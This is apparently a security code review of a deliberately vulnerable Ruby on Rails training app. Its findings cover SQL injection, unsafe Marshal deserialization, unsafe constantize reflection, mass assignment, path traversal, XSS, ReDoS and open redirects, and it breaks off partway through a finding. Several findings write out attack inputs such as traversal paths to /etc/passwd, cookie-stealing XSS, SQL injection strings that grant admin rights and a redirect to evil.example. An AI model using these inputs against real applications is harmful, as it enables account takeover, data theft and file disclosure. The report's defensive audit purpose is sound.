
## Dockerfile

### [MEDIUM] Container runs as root (no `USER` directive)
- **File**: `Dockerfile:9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
   9  ADD . /myapp
```
- **Explanation**: The Dockerfile never drops privileges — there is no `USER` instruction, and `ruby:3.4.1` defaults to `root`. The Rails/Ruby application therefore runs as UID 0 inside the container. Any RCE or file-write bug in the application (the usual outcome for a web app) immediately grants an attacker root inside the container: they can install persistence tooling, modify application code and gems, write to world-writable paths, and attempt container-escape or kernel attacks that are far harder as a non-privileged user (especially on hosts with permissive runtimes, host-path mounts, `--privileged`, or a shared kernel with eBPF/capability exposure). Adding `RUN useradd -r app && chown -R app /myapp` plus `USER app` (or a multi-stage build with a dedicated non-root user) removes this.

### [MEDIUM] Whole build context copied into image, leaking secrets into image layers
- **File**: `Dockerfile:9`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
   9  ADD . /myapp
```
- **Explanation**: `ADD . /myapp` blindly copies the entire build context into the image. There is no accompanying `.dockerignore`, so anything present in the working tree ships into the final, distributable image: `.git` history (frequently containing previously committed credentials, tokens, and DB passwords), `.env` / `config/master.key` / `config/credentials.yml.enc`, `docker-compose*.yml` with production passwords, TLS keys, and developer dotfiles (`~/.aws`, `.npmrc`, `.netrc`). Because Docker layers are immutable and cached by registries, removing the file later with another `RUN rm` does **not** remove it from history — anyone with `docker pull`/`docker history` or access to the registry recovers the secrets. Only the needed files should be copied (explicit `COPY` of specific paths), and a `.dockerignore` should exclude `.git`, `.env*`, `config/master.key`, and key material.

### [LOW] Unpinned base image tag and package/gem versions (supply-chain drift)
- **File**: `Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
   1  FROM --platform=linux/amd64 ruby:3.4.1
   2  RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
   7  RUN gem install bundler
```
- **Explanation**: The base image is referenced only by a mutable tag (`ruby:3.4.1`, not pinned by `@sha256:` digest), and the `apt-get install` of `build-essential`, `libpq-dev`, and `nodejs` as well as `gem install bundler` resolve to whatever is newest at build time. Two consequences: (1) builds are non-reproducible, so a rebuilt image silently pulls in new upstream code that has never been reviewed or tested by your pipeline; (2) a compromised or malicious upstream version (or an unpinned bundler that changes dependency-resolution behaviour) is pulled in automatically with no diff to review. Pin the base image by digest, pin Debian to a specific suite (`ruby:3.4.1-bookworm`), pin the `bundler` gem version, and add `rm -rf /var/lib/apt/lists/*` plus `--no-install-recommends` to reduce the installed attack surface.

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass — admin check keyed on attacker-controlled parameter
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863
- **Evidence**:
```
  before_action :administrative, if: :admin_param, except: [:get_user]
...
  def admin_param
    params[:admin_id] != "1"
  end
```
- **Explanation**: The authorization filter is conditioned on a value taken directly from the request. Any non-admin user simply appends `admin_id=1` (the hardcoded super-admin id) to the request and `params[:admin_id] != "1"` evaluates to `false`, so `:administrative` is never run. Every action in this controller (`dashboard`, `analytics`, `get_all_users`, `update_user`, `delete_user`) becomes reachable by an unprivileged (or, depending on `ApplicationController`, unauthenticated) user. In `update_user`, the same `admin_id=1` is then used to look up the record, so the attacker can overwrite the super-admin account (e.g. `user[password]=...`) and take it over; in `delete_user` they can wipe users. Note also that the check is inverted-by-omission: any request that omits `admin_id` entirely *is* checked, which makes the "1" sentinel the only bypass, but it is trivially guessable.

### [CRITICAL] Mass assignment via `to_unsafe_h` bypasses strong parameters
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```
      # VULNERABILITY: Using params[:user] directly without strong parameters
      # This allows mass assignment of any user attribute including 'admin'
      # See wiki: Extras:-Mass-Assignment-Admin-Role.md
      user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
      user_params ||= params[:user]

      # Filter out password fields if blank to avoid validation errors
      filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

      user.update(filtered_params)
```
- **Explanation**: `to_unsafe_h` explicitly discards Rails' strong-parameters protection, and the only post-filter is the removal of *blank* password keys — no attribute allow-list. An attacker controls every attribute written to the `User` record: `admin: true` (privilege escalation to super-admin), `role`, `email`, `id`, `approved`, or any other model attribute. Combined with the `admin_id=1` authorization bypass above, an unprivileged user can POST `user[admin]=true&user[password]=newpass&admin_id=1` and fully compromise the super-admin account. This is the exact anti-pattern the in-code comment acknowledges.

### [HIGH] Missing authorization / IDOR on `get_user` exposes arbitrary user records
- **File**: `app/controllers/admin_controller.rb:27`
- **CWE**: CWE-862
- **Evidence**:
```
  def get_user
    @user = User.find_by_id(params[:admin_id].to_s)
    arr = ["true", "false"]
    @admin_select = @user.admin ? arr : arr.reverse
  end
```
- **Explanation**: `get_user` is listed in `except: [:get_user]` of the only authorization filter in the controller, so `:administrative` is never applied to it, and no object-level ownership check is performed. Any caller can enumerate `admin_id=1,2,3...` and render the record of any user (plus their admin flag), leaking PII and confirming which accounts are privileged for targeted attacks. A `nil` result also raises `NoMethodError` on `@user.admin`, producing a 500 and an enumeration oracle.

### [MEDIUM] SQL injection through user-supplied column names in analytics
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```
    if params[:field].nil?
      fields = "*"
    else
      fields = custom_fields.join(",")
    end

    if params[:ip]
      @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```
  def custom_fields
    params.require(:field).keys
  end
```
- **Explanation**: The list of columns passed into `Analytics.hits_by_ip` is built from the *keys* of the request's `field` parameter, which is fully attacker-controlled, and `params[:ip]` is likewise passed unvalidated. Column/field lists cannot be bound as prepared-statement parameters, so models that consume such a `fields` argument almost always do string interpolation into `select`/`order`/`group` (`select #{fields}`), which yields SQL injection (data exfiltration of any table, and in many configurations file/OS-level impact). Even with quoted identifiers, arbitrary column selection allows reading restricted columns. The identifiers must be validated against a hard-coded allow-list of real column names before use.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unsafe reflection: attacker-controlled class name passed to `constantize`

- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **File**: `app/controllers/api/v1/mobile_controller.rb:17`
- **CWE**: CWE-470
- **Evidence**:
```
  def show
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.find(params[:id]).to_json
    end
  end

  def index
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.all.to_json
```
- **Explanation**: The name of the class to be loaded and queried is taken straight from the request (`?class=...`) and resolved with `classify.constantize`. There is no allow‑list, so an unauthenticated attacker can enumerate the entire application's constant namespace (`users`, `admins`, `payments`, `credentials`, `api_tokens`, `admin/audit_logs`, namespaced engines/gems, etc.) and get back `model.all.to_json` — a JSON dump of every row of every table — or `model.find(params[:id]).to_json` for a single record. Because `to_json` serializes *all* attributes, this leaks password/password-digest hashes, API keys, tokens, session secrets, PII and internal records. Any constant that happens to respond to `all`/`find` (ActiveRecord relations, `ApplicationRecord` descendants, gems with `find` class methods) is reachable, and the attacker also controls the query target, enabling full read access to data the API was never meant to expose. Secondary impact: `model.all.to_json` with no pagination allows trivial resource-exhaustion/DoS on large tables, and unmatched constants raise `NameError`/`NoMethodError` (information disclosure via stack traces when debug mode is on).

### [HIGH] Missing authentication — `skip_before_action :authenticated` exposes the endpoints anonymously

- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
  before_action :mobile_request?
```
- **Explanation**: The controller explicitly opts out of the application-wide authentication filter and never adds any other identity/authorization check (no `current_user`, no policy/ability check, no API token scope). Combined with the user-supplied `class` parameter, *any* remote, unauthenticated client can call `GET /api/v1/mobile?class=<model>` and `GET /api/v1/mobile/<id>?class=<model>` and read arbitrary database contents. There is also no object-level authorization, so even records belonging to other tenants/users are returned.

### [MEDIUM] Broken access gate: "mobile" check is client-spoofable and does not abort the filter chain

- **File**: `app/controllers/api/v1/mobile_controller.rb:26`
- **CWE**: CWE-807
- **Evidence**:
```
  def mobile_request?
    if session[:mobile_param]
      session[:mobile_param] == "1"
    else
      request.user_agent =~ /ios|android/i
    end
  end
```
- **Explanation**: This is the only gating filter on the controller and it is not a security control. (1) It trusts a purely client-supplied value: the decision is made from the `User-Agent` header, which any attacker sets to `Mozilla/5.0 (iPhone)` with `curl`, and from `session[:mobile_param]`, a session key that in the common Devise "mobile feature" pattern is user-writable (`?mobile_param=1` / a profile parameter), so the attacker picks the branch they want. (2) A Rails `before_action` only halts the chain when the callback renders/redirects or `throw :abort` is used; returning `false` here does **not** stop the request, so the `show`/`index` actions execute even when the method returns `false`/`nil`. The result is that the "mobile only" restriction provides zero enforcement and the actions are reachable from any client, compounding the missing-authentication issue above.

## app/controllers/application_controller.rb

Analysis of `app/controllers/application_controller.rb`:

### [CRITICAL] Cross-Site Request Forgery protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
   # Our security guy keep talking about sea-surfing, cool story bro.
   # Prevent CSRF attacks by raising an exception.
   # For APIs, you may want to use :null_session instead.
   #protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so `ActionController::Base` performs no per-form CSRF token verification for any action in this controller (and subclasses). Because authentication here is cookie/session based (`cookies[:auth_token]` / `session[:user_id]`), an attacker can craft a page that submits state-changing requests (e.g., changing settings, transferring data, modifying records) using the victim's automatically-attached session cookie. Rails does not enable forgery protection globally by default, so it is effectively disabled here. This allows any state-changing operation to be performed on behalf of an authenticated user.

### [HIGH] No-op `sanitize_font` helper allows CSS/HTML injection (XSS)
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
   def sanitize_font(css)
     css
   end
```
- **Explanation**: `sanitize_font` is exposed to views via `helper_method :sanitize_font` (line 4) and is clearly intended to sanitize user-supplied font/CSS strings, but it returns its argument unchanged. Any view that passes untrusted input through this helper and renders it into markup (e.g., an inline `style=`/`<style>` block, or a font-name field) will emit attacker-controlled content verbatim, enabling XSS payloads such as `</style><script>…</script>`, `url(javascript:…)`, or CSS-based data exfiltration. The sanitizer provides no protection, so all downstream escaping assumptions are broken.

### [MEDIUM] Host header injection in mailer default URL options
- **File**: `app/controllers/application_controller.rb:15`
- **CWE**: CWE-346
- **Evidence**:
```
   def mailer_options
     ActionMailer::Base.default_url_options[:protocol] = request.protocol
     ActionMailer::Base.default_url_options[:host]     = request.host_with_port
   end
```
- **Explanation**: `default_url_options[:host]` is set from the attacker-influenced `Host` header (`request.host_with_port`). Because `ActionMailer::Base.default_url_options` is global mutable state applied to every outgoing mail, any email generated (password-reset links, confirmation links, etc.) during a request whose `Host` header was attacker-controlled will embed a link to the attacker's domain. An attacker capable of influencing the Host header (e.g., via a proxy/cache poisoning or a request to an unvalidated endpoint) can redirect a victim's password-reset/confirmation link, capturing credentials or tokens and leading to account takeover.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary File Read via Path Traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11`
- **CWE**: CWE-22
- **Evidence**:
```
  def download
    begin
      path = params[:name]
      file = params[:type].constantize.new(path)
      send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is taken straight from the request and used as a filesystem path with no canonicalisation, no `File.expand_path` prefix check, and no confinement to the intended `public/data` directory. An attacker can supply `name=../../../../etc/passwd` (or `../../../config/secrets.yml`, `../../config/database.yml`, `../../../proc/self/environ`, etc.) together with a class that wraps a path in a readable IO object, and `send_file` will stream the resulting file back as an attachment. Because this endpoint is only guarded by the (implicitly shared) user context, any user able to reach the route can exfiltrate application secrets, DB credentials, or other tenants' uploaded benefit forms (which contain PII). The empty `rescue` also hides the abuse from logs.

### [HIGH] Unsafe Reflection — attacker-controlled `constantize`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```
      file = params[:type].constantize.new(path)
      send_file file, disposition: "attachment"
```
- **Explanation**: The class to instantiate is chosen entirely by the attacker via `params[:type]`. `String#constantize` resolves any constant reachable from the app, so the attacker picks which Ruby/Rails class receives the (unvalidated) path. `send_file` accepts an IO object, so `?type=File&name=/etc/passwd` (or `Tempfile`, `ActionDispatch::FileHandler`-adjacent wrappers, etc.) yields arbitrary file disclosure without needing the "intended" benefit-form class. It also lets an attacker force instantiation of arbitrary application classes with an attacker-controlled constructor argument, which can trigger destructive/unexpected behaviour and is a well-known gadget primitive (e.g. classes whose `new` performs writes, deletes, or network calls), plus a DoS vector by constantizing expensive/object-graph classes.

### [HIGH] Sensitive uploaded documents stored under the public web root
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-552
- **Evidence**:
```
    def load_uploaded_files
      data_path = Rails.root.join("public", "data")
      @uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Uploaded benefit forms — documents that typically contain government/medical PII, SSNs, bank details — are written into `public/data`. Anything under `public/` is served statically by the web server (nginx/AWS S3/Phusion+nginx in typical deployments), completely bypassing this controller, its authentication filters and its authorization logic. Anyone on the internet who guesses or enumerates a filename (`/data/<name>.pdf`) can download the document directly, even if the `download` action were fixed or locked down. Storage of sensitive uploads must live outside the document root (e.g. `Rails.root/private` or object storage with signed URLs).

### [MEDIUM] Broken Access Control — any user can read every user's uploaded files
- **File**: `app/controllers/benefit_forms_controller.rb:71`
- **CWE**: CWE-639
- **Evidence**:
```
      @uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Files are stored in one global directory with no per-user partitioning and `download` performs no ownership check at all — it only echoes `current_user.id` back into the redirect URL (`user_benefit_forms_path(user_id: current_user.id)`), which is attacker-controllable and never validated against the requested file. `load_uploaded_files` then lists *every* file in `public/data` to whichever user renders `index`, and `download` will happily serve any of them. Result: horizontal privilege escalation — user A enumerates and downloads user B's benefit forms via `download?type=...&name=<any listed file>`, or simply by tampering with `user_id` in the URL to reach other users' form pages.

### [LOW] Internal exception details leaked to the browser
- **File**: `app/controllers/benefit_forms_controller.rb:61`
- **CWE**: CWE-209
- **Evidence**:
```
      rescue => e
        flash[:error] = "Failed to upload file: #{e.message}"
      end
```
- **Explanation**: Raw exception messages from the storage layer are rendered back into the page/flash. Upload-related failures commonly include absolute server paths (`/var/app/public/data/...`), the underlying exception class, or filesystem/permission details, which gives an attacker the exact directory needed to weaponise the public-web-root exposure above and the path traversal in `download`. Errors should be logged server-side and a generic message shown.

## app/controllers/password_resets_controller.rb

## Findings

### [CRITICAL] Unsafe Deserialization of User-Controlled Parameter (RCE)
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
  def reset_password
    user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `params[:user]` is fully attacker-controlled and is passed straight into `Marshal.load`. Ruby's Marshal reader will instantiate whatever objects the attacker serializes in the Base64 blob. By chaining gadget objects (`IO`, `Dir`, `Struct`/`OpenStruct` with `method_missing`, ERB templates, etc.) an unauthenticated attacker (the action is explicitly exempt from authentication via `skip_before_action :authenticated` on line 3) can achieve arbitrary command execution on the server — e.g. a payload invoking `system("...")`, or a `Net::ReadAdapter`-style gadget for exfiltration. Even absent a full RCE gadget, crafted payloads cause crashes/DoS. The same code path also completely bypasses the token check in `confirm_token`: the password is changed with nothing but a hand-crafted Marshal blob, so any user's password can be set without possessing a reset token.

---

### [HIGH] Predictable, Unsalted Password-Reset Token (MD5 of email)
- **File**: `app/controllers/password_resets_controller.rb:47`
- **CWE**: CWE-330
- **Evidence**:
```ruby
    def generate_token(id, email)
      hash = Digest::MD5.hexdigest(email)
      "#{id}-#{hash}"
    end
```
- **Explanation**: The reset token contains **no secret and no entropy** — it is simply `"<user_id>-<md5(user_email)>"`. An attacker only needs to know the victim's email address (frequently public / obtainable via registration, enumeration, or breach data) and can compute `Digest::MD5.hexdigest(email)` locally to mint a valid token for that user, then complete the reset flow and take over the account. There is no expiry, no one-time use, and no server-side storage/invalidation, so a token leaked in a mailbox or proxy log remains valid forever. `Digest::MD5` is also a cryptographically broken hash (CWE-328). The comparison in `is_valid?` (line 60) uses a plain `==`, which is not constant time.

---

### [HIGH] Reflected Cross-Site Scripting via `html_safe` on User Input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
        flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated directly into the message and then marked `html_safe`, which disables Rails' HTML escaping when the flash is rendered in the layout. An attacker can craft a link such as `/forgot_password?email=<img src=x onerror=alert(document.cookie)>` (or `<script>` payload); when the victim clicks it, arbitrary JavaScript runs in their origin, enabling session/cookie theft, CSRF-token harvesting, and forced actions on their behalf.

---

### [LOW] User Enumeration via Differential Response in Forgot-Password Flow
- **File**: `app/controllers/password_resets_controller.rb:32`
- **CWE**: CWE-204
- **Evidence**:
```ruby
    if @user && password_reset_mailer(@user)
      flash[:success] = "Password reset email sent to #{params[:email]}"
      redirect_to :login
    else
      flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The controller returns two clearly distinguishable responses: a success flash when `User.find_by_email(params[:email])` finds a record, and an error flash when it does not. Because the action is unauthenticated (`skip_before_action :authenticated`), an attacker can script bulk submissions of an email list and reliably determine which addresses are registered accounts, which can then be combined with the predictable-token flaw above to take over verified accounts. Responses should be uniform ("if that address exists, an email has been sent") with no timing/length difference.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in `destroy` (missing ownership check)
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
  def destroy
    pay = Pay.find_by_id(params[:id])
    if pay.present? and pay.destroy
      flash[:success] = "Successfully Deleted Entry"
    else
      flash[:error] = "Unable to process that request at this time"
    end
    redirect_to user_pay_index_path
  end
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no scoping to `current_user` (e.g. `current_user.pay` or `Pay.where(user_id: current_user.id).find(params[:id])`). Any authenticated user can enumerate sequential integer IDs and destroy another user's direct-deposit/bank-account record, causing data loss and denial of payment processing for the victim. This is a classic IDOR / broken object-level authorization flaw (also trivially reachable cross-site if the route accepts GET or CSRF protection is disabled).

### [HIGH] Decryption Oracle – Arbitrary Ciphertext Decrypted via `decrypted_bank_acct_num`
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-200
- **Evidence**:
```
  def decrypted_bank_acct_num
    decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
    respond_to do |format|
      format.json { render json: {account_num: decrypted || "No Data" } }
    end
  end
```
- **Explanation**: The action feeds fully user-controlled ciphertext straight into the application's decryption routine and returns the resulting plaintext, without verifying that the ciphertext belongs to the requesting user (no lookup of `current_user.pay` or any authorization check). This turns the endpoint into a general-purpose decryption oracle: an attacker who obtains encrypted values from any other source — database dumps, backups, log leaks, another user's JSON payloads, or stored values belonging to a different tenant — can post them here and recover plaintext bank account/routing numbers. It also enables ciphertext manipulation/experimentation (padding or ECB/CBC bit-flipping confirmation) against the shared secret key. The impact is bulk exposure of other users' sensitive financial data and, if the underlying cipher is deterministic (e.g. AES-ECB), it allows correlation and confirmation of guessed account numbers.

_Note: `_No vulnerabilities found._` does not apply; the issues above are exploitable in the code shown._

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via unvalidated `params[:url]` in login flow
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
  def create
    path = params[:url].present? ? params[:url] : home_dashboard_index_path
```
```
        redirect_to path
```
- **Explanation**: The post-authentication redirect target is taken verbatim from the request. An attacker crafts a link such as `https://app.example.com/login?url=https://evil.example/phish` (or the protocol-relative form `//evil.example/phish`). The victim authenticates on the genuine site and is immediately bounced to the attacker's host, which inherits the trust established by the real domain — a classic credential/phishing and token-theft vector (it also bypasses naive allow-lists that only check the login endpoint itself). The same parameter is stored in `@url = params[:url]` in `new`, so an attacker-controlled value is also fed back into the sign-in view. The value must be constrained to a relative local path (e.g. `redirect_to path, allow_only_local_paths` / validate against `URI.parse` with `relative?` and no `//` prefix) or matched against a fixed whitelist.

### [MEDIUM] Session fixation — session identifier not rotated on successful login
- **File**: `app/controllers/sessions_controller.rb:24`
- **CWE**: CWE-384
- **Evidence**:
```ruby
      if params[:remember_me]
        cookies.permanent[:auth_token] = user.auth_token
      else
        session[:user_id] = user.id
      end
```
- **Explanation**: On privilege elevation the controller writes `session[:user_id]` into the *existing, pre-authentication* session without calling `reset_session`, so the attacker-supplied/attacker-observed session ID remains valid after login. An attacker who can plant a session cookie (XSS on a sibling subdomain, network MITM over HTTP, a leaked/forced cookie, or a login-CSRF pre-seeded session) obtains a session that becomes fully authenticated once the victim signs in, yielding full account takeover. The same code also leaves the session un-rotated across privilege changes and, in the `remember_me` branch, keeps any previously set `session[:user_id]` alongside the new persistent cookie.

### [MEDIUM] Persistent authentication cookie issued without `Secure`/`HttpOnly`/`SameSite` and without rotation
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-614
- **Evidence**:
```ruby
        cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: `cookies.permanent[:auth_token] = ...` emits a ~20-year `Set-Cookie` with only `path=/`: no `secure` flag, no `httponly` flag and no `same_site` restriction (Rails does not add these to arbitrary cookie writes). The value is the long-lived `auth_token` credential, so it is transmitted in cleartext on any plain-HTTP request (sniffable on Wi‑Fi/proxy) and is readable by any injected script or any third-party frame/subdomain, granting indefinite account persistence that survives password changes. Because the token is never rotated on login (or on `remember_me` re-issue), a previously stolen token remains valid forever. It should be `cookies.permanent.signed[:auth_token] = { value: ..., secure: true, httponly: true, same_site: :lax }` with a per-login regenerated secret.

### [LOW] Unhandled exception path on failed authentication (crash / error disclosure)
- **File**: `app/controllers/sessions_controller.rb:16`
- **CWE**: CWE-754
- **Evidence**:
```ruby
    begin
      # Normalize the email address, why not
      user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
    rescue RuntimeError => e
      # don't do ANYTHING
    end

    if user
      ...
    else
      flash[:error] = e.message
      render "sessions/new"
    end
```
- **Explanation**: `e` is scoped to the `rescue` body, so at line 28 it is always `nil`; every failed authentication therefore raises `NoMethodError: undefined method 'message' for nil` and returns a 500 instead of a controlled rejection. An attacker can trivially generate an unbounded stream of unhandled exceptions against the login endpoint (error/log flooding, alert-noise DoS), and any error-reporting configuration that renders detailed exception pages (development/staging, or misconfigured production) discloses source paths and internals. Additionally, echoing the raw internal exception message to the browser is a user-enumeration/information-disclosure channel. Authentication failures must be handled with an explicit result object and a generic, non-discriminating flash message.

## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service (ReDoS) in `redos_username`
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
    def redos_username
      username = params[:username]

      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/

      begin
        start_time = Time.now
        is_valid = username =~ username_pattern
```
- **Explanation**: `params[:username]` is fully attacker-controlled and is matched against `/^(a+)+$/`, the canonical nested-quantifier pattern. A request such as `GET /…redos_username?username=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaX` forces the regex engine to try every possible partition of the `a`-run across the outer `(…)+` group before failing at the anchored end. Work grows exponentially with input length, so a ~40-character non-matching string pins a single Ruby thread at ~100% CPU for a very long time. Because the controller executes `skip_before_action :authenticated` (line 4), any anonymous internet client can trigger this, and repeated concurrent requests exhaust the Puma worker/thread pool, producing a full application denial of service. The endpoint also returns `time_elapsed`, giving the attacker a direct measurement of CPU consumed per payload. Note that a rescue for `Regexp::TimeoutError` does not mitigate this — Ruby's `Regexp.timeout` is `nil` (unlimited) unless explicitly configured, and even when configured it merely converts each request into a 1-second CPU-burning request.

### [MEDIUM] Regular Expression Denial of Service (ReDoS) in `redos_email`
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
      email = params[:email]

      # VULNERABLE: Complex email regex with nested quantifiers
      # This pattern is susceptible to catastrophic backtracking
      email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
        is_valid = email =~ email_pattern
```
- **Explanation**: This is the well-known backtracking-prone email pattern: the domain portion contains a nested quantifier `(([a-zA-Z0-9\-]+\.)+)` nested inside an alternation, combined with `[a-zA-Z0-9_\-\.]+` which also matches dots. Input such as `aaaaaaaaaaaa@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaX` (no valid TLD, so the match must fail and backtrack) causes exponential blow-up in the number of ways the engine can split the repeated `([a-zA-Z0-9\-]+\.)` group. The string comes straight from `params` with no length limit, so a single unauthenticated GET request (authentication is skipped at line 4) can hang a worker thread for an extended period; parallel requests take down the application. Unlike the `redos_email_safe` action below (which uses `URI::MailTo::EMAIL_REGEXP`), this code path is reachable by attackers.

### [MEDIUM] Missing Authentication on Entire Controller (Unauthenticated Exposure of `credentials` and Expensive Endpoints)
- **File**: `app/controllers/tutorials_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```ruby
class TutorialsController < ApplicationController
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` disables the application's authentication filter for *every* action in this controller, and no per-action `before_action :require_login`-style guard is added back. As a result, any anonymous visitor can (a) request the `credentials` action, which renders a page intended to present credential/secret material, and (b) hit the deliberately CPU-expensive `redos_email` / `redos_username` endpoints without needing an account, turning a resource-exhaustion bug into a trivially scalable, unauthenticated DoS and removing any rate-limit/abuse-attribution barrier based on user identity. Authentication controls should be enforced globally in `ApplicationController` and only opted out of for the specific public actions that truly require it (e.g. via `only:`/`except:` lists), never blanket-disabled.

### [LOW] Sensitive Internal State Reflected to Unauthenticated Clients via Timing and Error Data
- **File**: `app/controllers/tutorials_controller.rb:30`
- **CWE**: CWE-209
- **Evidence**:
```ruby
        render json: {
          valid: is_valid.present?,
          time_elapsed: elapsed_time,
          message: "Email validation completed"
        }
...
      rescue Regexp::TimeoutError => e
        elapsed_time = Time.now - start_time
        Rails.logger.warn "[SECURITY] ReDoS attempt detected - pattern: email validation, elapsed: #{elapsed_time}s"

        render json: {
          error: "Timeout",
          message: "Email validation timed out - possible ReDoS attack",
          time_elapsed: elapsed_time
        }, status: :bad_request
```
- **Explanation**: The response body echoes the server-side wall-clock duration of the regex evaluation (`time_elapsed`) back to the caller, and the timeout branch confirms that an internal `Regexp::TimeoutError` was raised. This gives an unauthenticated attacker a precise, per-request oracle for tuning ReDoS payloads against the real server, effectively automating and amplifying the denial-of-service conditions above. Combined with the `rescue => e; render json: { error: e.message }` pattern in `check_dependencies` (line 189), internal exception messages are also returned verbatim to remote users, which can leak library paths and configuration details useful for further targeting.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection via interpolated `params[:user][:id]`
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
    user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw `user[id]` parameter is interpolated directly into an SQL string with no sanitization, quoting, or bind variables. An attacker can break out of the literal and inject arbitrary SQL, e.g. `user[id]=1' OR '1'='1` to update/return an arbitrary (first) row, or `1'; UPDATE users SET admin=true WHERE email='attacker@x.com'; --` style payloads / `UNION SELECT` subqueries depending on the adapter and permissions. This allows full read of the database (password hashes, PII) and destructive writes, and can be chained with the missing authorization check below to target any account.

### [CRITICAL] Broken Access Control / IDOR: arbitrary user update, password change and privilege escalation
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
    user = User.where("id = '#{params[:user][:id]}'")[0]

    if user
      user.update(user_params_without_password)
      if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
        user.password = params[:user][:password]
      end
      message = true if user.save!
```
- **Explanation**: `update` resolves the target record from a client-supplied `user[id]` instead of from `current_user`, and never verifies that the session user owns the record (the redirect on line 38 merely *displays* `current_user.id`). Any authenticated (and, if a matching route exists, even unauthenticated) user can POST `user[id]=<victim>` together with `user[email]`, `user[admin]=true`, `user[password]`/`user[password_confirmation]` to overwrite any account's email, set its password (no current-password or re-authentication check), and grant themselves `admin: true`. This is complete account takeover of every user, including administrators.

### [HIGH] Mass Assignment via `permit!` in signup allows privilege/attribute injection
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
  def user_params
    params.require(:user).permit!
  end
```
- **Explanation**: `permit!` whitelists *every* submitted key, and the result is fed straight into `User.new(user_params)` on line 11 for an unauthenticated action (`skip_before_action :authenticated, only: [:new, :create]`). An attacker can add fields the model exposes — e.g. `user[admin]=true`, `user[role]=admin`, `user[confirmed]=true`, `user[id]=1` — and the record is saved with those values, then immediately logged in (`session[:user_id] = user.id`). This yields self-elevation to administrator and bypass of any flag the application uses to gate features.

### [HIGH] Mass Assignment: `admin` is a permitted attribute in the profile update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-269
- **Evidence**:
```ruby
  # unpermitted attributes are ignored in production
  def user_params_without_password
    params.require(:user).permit(:email, :admin, :first_name, :last_name)
  end
```
